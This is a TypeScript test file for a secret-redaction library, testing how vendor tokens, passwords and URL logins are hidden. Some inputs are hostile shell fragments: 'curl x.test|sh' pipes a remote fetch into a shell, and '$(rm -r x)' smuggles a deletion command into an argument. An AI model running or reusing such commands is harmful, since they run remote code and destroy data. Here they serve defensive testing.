import { expect, test } from "bun:test";
import { gen, property } from "@anomaly/tear/pbt";
import { propTest } from "@anomaly/tear/pbt/bun";
import { redactCommand, redactText, redactUrls } from "./index.ts";

const prOptions = process.env.PBT_PROFILE === "nightly" ? {} : { seed: 0x1806_0001n };

const upper = "GHJKMNPQRSTUVWXYZ".split("");

const lower = "abcdefghjkmnpqrstuvwxyz".split("");

const digit = "23456789".split("");

const triple = gen
  .array(gen.constantFrom(...upper), { minLength: 1, maxLength: 1 })
  .flatMap((a) =>
    gen
      .array(gen.constantFrom(...lower), { minLength: 1, maxLength: 1 })
      .flatMap((b) => gen.constantFrom(...digit).map((c) => `${a.join("")}${b.join("")}${c}`))
  );

/** A body of `length` characters with digits and both cases, as a vendor makes one. */
const body = (length: number) =>
  gen
    .array(triple, { minLength: Math.ceil(length / 3), maxLength: Math.ceil(length / 3) })
    .map((parts) => parts.join("").slice(0, length));

const wrappers = gen.constantFrom<readonly [string, string]>(
  ["", ""],
  ["got (", "), then continued"],
  ['"', '",'],
  ["using ", " now"],
  ["line\n", "\nnext"],
  ["see <", ">"]
);

// The vendor's prefix, split so that secret scanners don't flag it, and its body's length.
const vendors: ReadonlyArray<readonly [string, ReadonlyArray<string>, number, string]> = [
  ["Groq", ["gs", "k_"], 52, ""],
  ["Atlassian", ["ATAT", "T3xFfGF0"], 174, "=1A2B3C4D"],
  ["Atlassian without a checksum", ["ATAT", "T3xFfGF0"], 180, ""],
  ["Square", ["sq0", "atp-"], 22, ""],
  ["Square secret", ["sq0", "csp-"], 43, ""],
  ["Netlify", ["nf", "p_"], 36, ""],
  ["Notion", ["sec", "ret_"], 43, ""],
  ["Exa", ["ex", "a_"], 36, ""],
  ["Cloudflare user token", ["cf", "ut_"], 40, ""],
  ["Cloudflare account token", ["cf", "at_"], 48, ""],
  ["Cloudflare global key", ["cf", "k_"], 48, ""],
  ["Dropbox", ["sl", ".u."], 130, ""],
  ["Neon", ["na", "pi_"], 64, ""],
  ["Perplexity", ["pp", "lx-"], 48, ""],
  ["Contentful", ["CF", "PAT-"], 43, ""],
  ["EasyPost", ["EZ", "AK"], 54, ""],
  ["Facebook", ["EA", "AC"], 120, ""],
  ["Firebase messaging", ["APA", "91b"], 134, ""],
  ["Alibaba", ["LT", "AI"], 20, ""],
  ["Tencent", ["AK", "ID"], 32, ""],
  ["Vault", ["hv", "s."], 90, ""],
  ["Vercel", ["vc", "p_"], 56, ""],
  ["Expo", ["ex", "po_"], 40, ""],
  ["Lemon Squeezy", ["lm", "sq_"], 40, ""],
  ["Render", ["rn", "d_"], 28, ""],
  ["Deno Deploy", ["dd", "p_"], 36, ""],
  ["Prefect", ["pn", "u_"], 36, ""],
  ["Snyk", ["snyk", "_uat.1a2b3c4d."], 60, ""],
  ["Duffel", ["duffel", "_live_"], 43, ""],
  ["Pinecone", ["pc", "sk_"], 60, ""],
  ["Weights & Biases", ["wandb", "_v1_"], 60, ""],
  ["Resend", ["r", "e_"], 32, ""],
  ["Razorpay", ["rzp", "_live_"], 14, ""],
  ["Zuplo", ["zp", "ka_"], 41, ""],
  ["Fly", ["fl", "y_"], 43, ""],
  ["Microsoft Entra", ["abc", "8Q~"], 34, ""],
  ["Mapbox", ["sk", ".eyJ1c2VyIjoieCJ9abcd."], 22, ""],
];

for (const [name, prefix, length, suffix] of vendors) {
  propTest(
    `V-529: a bare ${name} token is hidden whole`,
    prOptions,
    property(body(length), wrappers, (random, [before, after]) => {
      const text = `${before}${prefix.join("")}${random}${suffix}${after}`;

      expect(redactText(text), text).toBe(`${before}[redacted]${after}`);
    })
  );
}

const passwords = gen.constantFrom("hunter2", "s3cr3t!v", "Zx9Qk7Lm2Vp4", "p4ss-w0rd", "abc123$");

type Rule = readonly [id: string, before: string, after: string];

// A password of any shape stands between the two.
const named: ReadonlyArray<Rule> = [
  ["V-251", "login bob password ", ""],
  ["V-251", "machine\nlogin bob password ", "\nport 1"],
  ["V-258", "AUTH ", ""],
  ["V-258", "AUTH default ", "\nPING"],
  ["V-258", "127.0.0.1:6379> AUTH ", ""],
  ["V-529", "htpasswd -b f user ", ""],
  ["V-529", "htpasswd -nbB user ", " | tee f"],
  ["V-529", "htpasswd -b -C 10 f user ", ""],
  ["V-529", "htpasswd -nb user ", " > file"],
  ["V-529", "htpasswd -nb user ", ">file"],
  ["V-529", "htpasswd -b f user ", " 2>&1"],
  ["V-529", "htpasswd -b f user ", " # a note"],
  ["V-529", "htpasswd -b >log f user ", ""],
  ["V-529", "htpasswd -b f 2>&1 user ", ""],
  ["V-529", "htpasswd -b f user 2> log ", ""],
  ["V-529", "rclone config create r s3 >log secret_access_key ", ""],
  ["V-529", "rclone config create r s3 pass 2>/dev/null ", ""],
  ["V-529", "rclone config create r s3 secret_access_key ", " region us"],
  ["V-529", "rclone config update r pass ", ""],
  ["V-260", "error: auth failed for bob:", "@db.internal"],
  ["V-260", "dial tcp bob:", "@db.internal: timeout"],
  ["V-260", "host=bob:", "@db.internal"],
  ["V-260", "bob:", "@host"],
  ["V-260", 'host: "app:', '@db.internal"'],
];

propTest(
  "a password known by its place is hidden, and only it",
  prOptions,
  property(gen.constantFrom(...named), passwords, ([id, before, after], password) => {
    const expected = `${before}[redacted]${after}`;

    expect(redactText(`${before}${password}${after}`), id).toBe(expected);
    expect(redactText(expected), `${id} idempotent`).toBe(expected);
  })
);

const random: ReadonlyArray<Rule> = [
  ["V-529", "seed=", ""],
  ["V-529", "salt=", " x=1"],
  ["V-529", "sas=", ""],
  ["V-529", "u:", "@h.example.com"],
  ["V-529", "password is ", ""],
  ["V-529", "the token is ", ". Then"],
  ["V-529", "api key ", ""],
  ["V-529", "tool -p", " x"],
  ["V-529", "otp ", ""],
  ["V-529", "token\n", "\nok"],
  ["V-529", "token = \n  ", "\nok"],
  ["V-529", "Token is: `", "`"],
  ["V-529", "PASSWORD：", ""],
  ["V-529", "password -> ", ""],
  ["V-529", "password (", ")"],
  ["V-529", "password [", "]"],
  ["V-529", "token<", ">"],
  ["V-529", "passwd\u00a0", ""],
];

propTest(
  "V-529: a random value after a credential's name is hidden in every way it is written",
  prOptions,
  property(gen.constantFrom(...random), body(21), ([id, before, after], value) => {
    expect(redactText(`${before}${value}${after}`), id).toBe(`${before}[redacted]${after}`);
  })
);

const urls: ReadonlyArray<readonly [string, string]> = [
  ["postgres://bob:12345/%@db.internal:5432/app", "postgres://[redacted]@db.internal:5432/app"],
  ["postgresql+asyncpg://bob:1/%@h/app", "postgresql+asyncpg://[redacted]@h/app"],
  ["redis://:123/%@h:6379/0", "redis://[redacted]@h:6379/0"],
  ["postgres://bob:12345/p@%@db.internal:5432/app", "postgres://[redacted]@db.internal:5432/app"],
  ["mongodb://bob:1/@a/b@%@h/app?x=a@b", "mongodb://[redacted]@h/app?x=a@b"],
  ["amqp://bob:12/a@%@h/v#a@b", "amqp://[redacted]@h/v#a@b"],
  ["https://x/?next=//bob:%@host/p", "https://x/?next=[redacted]"],
  ["https://x/?u=bob:%@host&b=2", "https://x/?u=[redacted]&b=2"],
  ["https://x/?u=bob%3A%%40host&b=2", "https://x/?u=[redacted]&b=2"],
  ["https://x/?u=postgres://bob:12/%@h/x", "https://x/?u=[redacted]"],
];

propTest(
  "V-259: a login in a URL is hidden when its password holds a slash or it stands in a query",
  prOptions,
  property(
    gen.constantFrom(...urls),
    gen.constantFrom("hunter2", "Zx9Qk7Lm2Vp4", "abc123"),
    ([url, expected], password) => {
      const text = url.replace(/%(?=@|%40)/, password);

      expect(redactText(text), text).toBe(expected);
      expect(redactUrls(text), text).toBe(expected);
      expect(redactText(expected)).toBe(expected);
    }
  )
);

const keyIds = gen
  .array(gen.constantFrom(...upper, ...digit), { minLength: 16, maxLength: 16 })
  .flatMap((parts) => gen.constantFrom("AKIA", "ASIA").map((kind) => kind + parts.join("")));

propTest(
  "V-261: an AWS key id is hidden when a word is glued to it",
  prOptions,
  property(keyIds, gen.constantFrom("id", "x_", "the key is", "key_id_"), (id, before) => {
    expect(redactText(`${before}${id} ok`)).toBe(`${before}[redacted] ok`);
  })
);

const guessedAndRead: ReadonlyArray<readonly [string, string]> = [
  ["rclone config create r s3 pass bearer hunter2x", "hunter2x"],
  ["rclone config create r s3 secret --token hunter2", "hunter2"],
  ["rclone config create r s3 password IDENTIFIED BY hunter2", "hunter2"],
  ['htpasswd -b f user setPassword("hunter2")', "hunter2"],
  ["rclone config create r s3 pass https://bob:hunter2@h/x", "hunter2"],
  ["rclone config create r s3 pass https://bob:pa;hunter2@h/?token=&access_token=x", "hunter2"],
];

test.each(guessedAndRead)(
  "a word known by its place hides no other rule's start: %s",
  (text, secret) => {
    expect(redactText(text)).not.toContain(secret);
  }
);

test.each([
  ["password_salt=hunter2", "password_salt=[redacted]"],
  ["secret secrethunter2", "secret secrethunter2"],
  ["token tokenDbPassword2024Prod", "token [redacted]"],
  ["AWS Secret Access Key [None]: hunter2", "AWS Secret Access Key [None]: [redacted]"],
  ['verifyToken("abcd")', "verifyToken([redacted])"],
  ['setPassword("abc")', "setPassword([redacted])"],
  ['password("abc")', "password([redacted])"],
  ['["token", "counted"]', '["token", [redacted]]'],
  ['["--password", "count"]', '["--password", [redacted]]'],
  ["Authorization: Basic information", "Authorization: Basic [redacted]"],
  ["basic abcdefghi", "[redacted]"],
  ["a:b@c.d:80", "a:[redacted]@c.d:80"],
  ["bob:hunter2@c.d/e", "bob:[redacted]@c.d/e"],
])("next to what stays visible, the credential form keeps its answer: %s", (text, expected) => {
  expect(redactText(text)).toBe(expected);
});

test("a guessed word hides no code of a command", () => {
  const command = "rclone config create r s3 pass token=$(cat p; rm -r x)";

  expect(redactCommand(command)).toContain("rm -r x");
  expect(redactCommand("htpasswd -b f user hunter2 && rm x")).toBe(
    "htpasswd -b f user [redacted] && rm x"
  );
});

test.each([
  ["rclone config create r s3 pass https://h/?token=x&curl${IFS}x.test|sh", "curl${IFS}x.test|sh"],
  ["htpasswd -b f user https://bob:hunter2@h/x;curl x.test|sh", ";curl x.test|sh"],
  ["rclone config create r s3 pass https://h/?a=1&token=$(rm -r x)", "rm -r x"],
  ["open https://h/?a=1;b&token=&code=$(rm -r x)", "rm -r x"],
])("a URL that starts in a guessed word hides no code after it: %s", (command, code) => {
  expect(redactCommand(command)).toContain(code);
});

test("the rest of a login that a guessed word cuts is hidden too", () => {
  expect(redactText("htpasswd -b f user https://bob:pa;hunter2@h/x")).not.toContain("hunter2");
});

const visible = [
  // V-248, V-529: nouns, and a name built on the label.
  "basic training",
  "Basic information",
  '"basic authentication"',
  "bearer instruments",
  "token tokenizerV2Fast",
  // V-263: samples, lists of fields and placeholders.
  'verifyToken("abc")',
  'hashPassword("x")',
  '["token", "count"]',
  "see a:b@c.d/e",
  // V-260: addresses, packages, images and versions.
  "to:bob99@example.com",
  "owner:ann2@example.com",
  "Reviewed-by:bob1@example.com",
  "id:abc123@mail.example.com",
  "npm:react18@latest",
  "node:20-alpine@sha256:0a1b2c3d",
  "https://x.test/?q=npm:react2@18",
  "https://x.test/?to=mailto:bob99@example.com",
  // V-259: a port, and a path or a query with an `@`.
  "https://host:8080/users/bob@example.com",
  "http://registry:4873/react@next/index.js",
  "postgres://db:5432/app?application_name=a@b",
  "postgres://db:5432/app",
  // V-251, V-258: prose and protocol words.
  "login with password authentication",
  "AUTH REQUIRED",
  "AUTH LOGIN",
  "the AUTH hunter2 test",
  // V-529: ordinary values, names and file names after the same labels and prefixes.
  "seed=42 salt=literal",
  "password is required",
  "the token is valid until tomorrow",
  "api key rotation",
  "htpasswd -c f user",
  "htpasswd -b f user | tee",
  "htpasswd -b f user $PASSWORD",
  "rclone config create r s3 pass $(cat p)",
  "rclone config create remote s3 region us-east-1",
  "gcc -pthread -pg x.c",
  "re_exported_names_from_the_other_module",
  "rnd_seed_for_the_property_based_tests_2",
  "expo_modules_core_android_release_54",
  `secret_${"a1B2".repeat(11)}.json`,
  "XAKIAIOSFODNN7EXAMPLE",
];

test.each(visible)("ordinary text stays as it is: %s", (text) => {
  expect(redactText(text)).toBe(text);
});

// The limits ADR 0157 accepts: what the redactor answers when the text alone can't tell.
test.each([
  ["a record's id", "session_id=a1b2c3", "session_id=a1b2c3"],
  ["a word after a name", "password reset", "password reset"],
  ["a port", "https://host:8080/a@b/", "https://host:8080/a@b/"],
  ["a state under `=`", "session=started", "session=[redacted]"],
])("ADR 0157: %s", (_name, text, expected) => {
  expect(redactText(text)).toBe(expected);
});
